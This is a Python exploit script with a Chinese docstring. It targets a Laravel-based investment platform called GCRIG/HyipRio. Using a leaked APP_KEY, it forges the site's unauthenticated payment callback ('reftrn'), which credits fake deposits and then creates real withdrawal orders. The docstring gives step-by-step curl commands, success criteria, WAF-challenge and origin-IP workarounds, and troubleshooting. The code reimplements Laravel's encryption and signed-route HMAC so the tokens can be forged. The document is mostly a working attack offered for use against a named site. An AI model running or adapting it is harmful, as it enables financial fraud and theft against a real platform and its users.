#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GCRIG（Laravel / HyipRio 投资盘）资金回调伪造：reftrn 自签 -> 假入账 -> 真提现建单

【漏洞结构】
Laravel 站点把"网关回调"实现成：
    GET /account/status/success?reftrn=<Crypt::encryptString(txn)>
该端点无 Cookie、无 CSRF、无签名头、无 Referer/来源校验。
reftrn 的机密性与完整性只依赖 APP_KEY。一旦 APP_KEY 泄漏（公开仓库里的
.env / .env.server 之类），任何人都能对"任意已知交易号"生成一个合法回调密文。
服务端 StatusController::success 解密后直接 Payment::paymentSuccess($txn)：
    Txn::update($txn,'success')  +  user.increment('balance', amount)
于是：假入金 -> 真余额 -> 真提现单。

【前置条件】
1) 一个普通自控账号（该站注册端 reCAPTCHA 服务端不校验，g-recaptcha-response
   任意非空即建号，见 kb: gcrig-account-register-recaptcha-not-validated-server-side）
2) APP_KEY（形如 base64:XXXX；本脚本从参数/环境变量读取，绝不硬编码）
3) 目标可达（直连源站 IP 需要 curl --resolve + 把 Host 指向站点域名，或走代理出口；
   前置 openresty 有 wsidchk JS 挑战时会间歇 403，需先解票拿 cookie）
4) 一张金额 >= 该网关 minimum_deposit 的 Pending 充值单（deposit/now 建单即返回 tnx，此时不入账）

【复现步骤（curl 口径；H=站点 Host，K=APP_KEY，jar=cookie 文件）】
# 1. 充值通道下限（决定假余额能否一次达到最小提现额）
curl -sk -b jar -c jar "https://H/account/index.php/user/deposit/gateway/TRON"
#    -> 200 {"gateway_code":"TRON","minimum_deposit":500,"maximum_deposit":10000000,...}
# 2. 建 Pending 充值单
curl -sk -b jar -c jar "https://H/account/index.php/user/deposit" | grep -o 'name="_token" value="[^"]*"'
curl -sk -b jar -c jar -X POST "https://H/account/index.php/user/deposit/now" \
     --data "_token=<TOKEN>&amount=600&gateway_code=TRON"
#    -> "Deposit Success"，deposit log 出现 tnx（如 TRXZIMVMOWB8L），Pending，余额不变
# 3. 离线自签
python gcrig_reftrn_forge.py enc TRXZIMVMOWB8L --app-key "$K"
#    -> reftrn / urlencode(reftrn) / 完整回调 URL
# 4. 伪造回调：不带任何 Cookie
curl -sk -i "https://H/account/status/success?reftrn=<URLENC>"
#    判据：HTTP 302，Location 带 ?expires=<ts>&signature=<64hex>
#    （该 302 由应用 Url::temporarySignedRoute 现场签发 = success 处理器确实执行并落库）
# 5. 回读账务
curl -sk -b jar "https://H/account/index.php/user/dashboard"     # Wallet / Funding
curl -sk -b jar "https://H/account/index.php/user/transactions"  # tnx = Deposit +600 Success
# 6. 用假余额建真实提现单（最小提现额 500，1% 手续费）
curl -sk -b jar -c jar -X POST "https://H/account/index.php/user/withdraw/now" \
     --data "_token=<TOKEN>&amount=500&withdraw_account=<id>"
#    -> 302 /account/index.php/user/notify
#    -> withdraw log 新单：-500 USD、-5 USD 手续费、Pending

【判据（必须同时成立）】
a) 回调 302 且 Location 含 expires + signature  —— 说明不是被 WAF/路由弹回首页
b) dashboard 的 Wallet/Funding 按伪造金额增加，transactions 里该 tnx 由 Pending -> Deposit Success
c) 增加后的余额能成功 POST withdraw/now 并生成 Pending 提现单（金额+手续费被真实扣减）
仅 a = 只证明处理器被执行；a+b = 余额伪造；a+b+c = 已进入平台真实提现账务链路。

【边界 / 别夸大口径】
- 已证：伪造入账 + 真实提现"建单"（订单号、扣款、手续费、待审流转都是平台真实数据）
- 未证：实际资金打款。手工提现方法要后台 /account/admin/withdraw/action-now 审批 + 线下打款；
  对 Withdraw 类型 tnx 再发自签回调只改流水状态，不触发下发。
- 仅当存在 type=auto 的提现方法时，建单才可能同步调网关 API 真实下发。
- 源码里 /ipn/{coinpayments,nowpayments,perfectmoney,btcpay} 与 /gateway/coingate/callback
  同样没有签名校验，但线上 403/405/500 且未产生入账 => 判未启用，别在这上面浪费轮次。

【失败常见原因】
1) 302 但余额没变：tnx 类型不是 Deposit/ManualDeposit（例如拿提现 tnx 去回调），或该 tnx 已 Success
2) 403 / 首页 200：前置 wsidchk JS 挑战未解，先拿 cookie 再打
3) 解密失败或 500：APP_KEY 不是该实例的，或 key 用法错了。
   Laravel 对 APP_KEY 是两种用法，别混：
   · Crypt::encryptString  -> base64_decode(去掉 "base64:" 前缀) 得到 32 字节作为 AES key
   · Url::temporarySignedRoute 的 HMAC -> 本目标实测用的是 APP_KEY **原字符串**
   signature 对不上时再试 base64 解码后的 key。
4) 回调跳到登录页：该路由被 auth 中间件保护 => 站点版本不同，此路不通。

【只读/离线部分】selftest / enc / dec / sigcheck 全部零网络，可在本地先确认 key 口径。
"""
import argparse
import base64
import hashlib
import hmac
import json
import os
import sys
from urllib.parse import quote

try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
except ImportError:  # pragma: no cover
    sys.stderr.write("[!] 需要 cryptography: pip install cryptography\n")
    raise


# ---------------------------------------------------------------- Laravel key
def crypt_key(app_key: str) -> bytes:
    """Crypt 使用的 key：'base64:' 前缀要先解码成 32 字节。"""
    if app_key.startswith("base64:"):
        return base64.b64decode(app_key[7:])
    return app_key.encode()


def signature_key(app_key: str) -> bytes:
    """Url::temporarySignedRoute 的 HMAC key。

    本目标实测：直接用 APP_KEY 原字符串（含 'base64:' 前缀）参与 HMAC。
    若 sigcheck 对不上，换成 crypt_key(app_key) 再试。
    """
    return app_key.encode()


# ------------------------------------------------------------------ PKCS#7
def pkcs7_pad(data: bytes, block: int = 16) -> bytes:
    n = block - len(data) % block
    return data + bytes([n]) * n


def pkcs7_unpad(data: bytes) -> bytes:
    n = data[-1] if data else 0
    return data[:-n] if 1 <= n <= 16 and n <= len(data) else data


# ------------------------------------------------- Crypt::encryptString 等价
def encrypt_string(plain: str, app_key: str) -> str:
    """等价 PHP: Crypt::encryptString($plain)

    载荷 = base64(json{iv, value, mac, tag})，其中
      iv    = base64(随机16字节)
      value = base64(AES-256-CBC(plain, key, iv, PKCS7))
      mac   = hex(HMAC-SHA256(iv_b64 + value_b64, key))
    """
    key = crypt_key(app_key)
    iv = os.urandom(16)
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    cipher = enc.update(pkcs7_pad(plain.encode())) + enc.finalize()
    iv_b64 = base64.b64encode(iv).decode()
    value_b64 = base64.b64encode(cipher).decode()
    mac = hmac.new(key, (iv_b64 + value_b64).encode(), hashlib.sha256).hexdigest()
    payload = json.dumps(
        {"iv": iv_b64, "value": value_b64, "mac": mac, "tag": ""},
        separators=(",", ":"),
    ).encode()
    return base64.b64encode(payload).decode()


def decrypt_string(token: str, app_key: str) -> str:
    """等价 PHP: Crypt::decryptString($token)；MAC 不对直接抛错（= APP_KEY 不对）。"""
    key = crypt_key(app_key)
    payload = json.loads(base64.b64decode(token))
    expect = hmac.new(
        key, (payload["iv"] + payload["value"]).encode(), hashlib.sha256
    ).hexdigest()
    if not hmac.compare_digest(expect, payload["mac"]):
        raise ValueError(
            "MAC mismatch —— APP_KEY 不对，或这不是 Crypt::encryptString 的产物"
        )
    dec = Cipher(
        algorithms.AES(key), modes.CBC(base64.b64decode(payload["iv"]))
    ).decryptor()
    raw = dec.update(base64.b64decode(payload["value"])) + dec.finalize()
    return pkcs7_unpad(raw).decode()


# ------------------------------------------- signedRoute 签名复算（判据辅助）
def laravel_signature(sign_string: str, app_key: str, use_base64_key: bool = False) -> str:
    key = crypt_key(app_key) if use_base64_key else signature_key(app_key)
    return hmac.new(key, sign_string.encode(), hashlib.sha256).hexdigest()


def cmd_enc(args) -> int:
    reftrn = encrypt_string(args.txn, args.app_key)
    print("reftrn      :", reftrn)
    print("urlencoded  :", quote(reftrn, safe=""))
    if args.host:
        base = args.host if args.host.startswith("http") else "https://" + args.host
        print(
            "callback URL: %s/account/status/success?reftrn=%s"
            % (base.rstrip("/"), quote(reftrn, safe=""))
        )
    return 0


def cmd_dec(args) -> int:
    print(decrypt_string(args.token, args.app_key))
    return 0


def cmd_sigcheck(args) -> int:
    got = args.signature.lower()
    for label, b64 in (("APP_KEY 原字符串", False), ("APP_KEY base64 解码后", True)):
        calc = laravel_signature(args.sign_string, args.app_key, use_base64_key=b64)
        print("%-22s %s  %s" % (label, calc, "MATCH" if calc == got else "-"))
    return 0


def cmd_selftest(_args) -> int:
    key = "base64:" + base64.b64encode(b"A" * 32).decode()
    ok = True
    samples = ["TRXZIMVMOWB8L", "TRXAAHWLEHFGE", "X" * 300]
    for s in samples:
        enc = encrypt_string(s, key)
        dec = decrypt_string(enc, key)
        good = dec == s
        ok &= good
        print("[%s] roundtrip %-16s len(enc)=%d" % ("PASS" if good else "FAIL", s[:16], len(enc)))
    # payload 结构自检
    p = json.loads(base64.b64decode(encrypt_string("hi", key)))
    struct_ok = sorted(p.keys()) == ["iv", "mac", "tag", "value"] and p["tag"] == ""
    ok &= struct_ok
    print("[%s] payload keys iv/value/mac/tag, tag 为空" % ("PASS" if struct_ok else "FAIL"))
    # 错误 key 必须被 MAC 拦住
    try:
        decrypt_string(encrypt_string("hi", key), "base64:" + base64.b64encode(b"B" * 32).decode())
        ok = False
        print("[FAIL] 错误 key 未被拦截")
    except ValueError:
        print("[PASS] 错误 key 被 MAC 拦截")
    print("ALL PASS" if ok else "SELFTEST FAILED")
    return 0 if ok else 1


def main() -> int:
    ap = argparse.ArgumentParser(description="Laravel reftrn 自签器（GCRIG / HyipRio 回调伪造）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("enc", help="生成 reftrn")
    p.add_argument("txn")
    p.add_argument("--app-key", default=os.environ.get("APP_KEY", ""))
    p.add_argument("--host", default="", help="填了就直接打印完整回调 URL")
    p.set_defaults(func=cmd_enc)

    p = sub.add_parser("dec", help="解密/校验抓到的 reftrn")
    p.add_argument("token")
    p.add_argument("--app-key", default=os.environ.get("APP_KEY", ""))
    p.set_defaults(func=cmd_dec)

    p = sub.add_parser("sigcheck", help="复算 temporarySignedRoute 的 signature")
    p.add_argument("--sign-string", required=True, help="去掉参数 signature 的完整 URL")
    p.add_argument("--signature", required=True)
    p.add_argument("--app-key", default=os.environ.get("APP_KEY", ""))
    p.set_defaults(func=cmd_sigcheck)

    p = sub.add_parser("selftest", help="离线自校验（零网络）")
    p.set_defaults(func=cmd_selftest)

    args = ap.parse_args()
    if getattr(args, "app_key", None) == "":
        sys.stderr.write("[!] 缺 --app-key（或环境变量 APP_KEY）\n")
        return 2
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
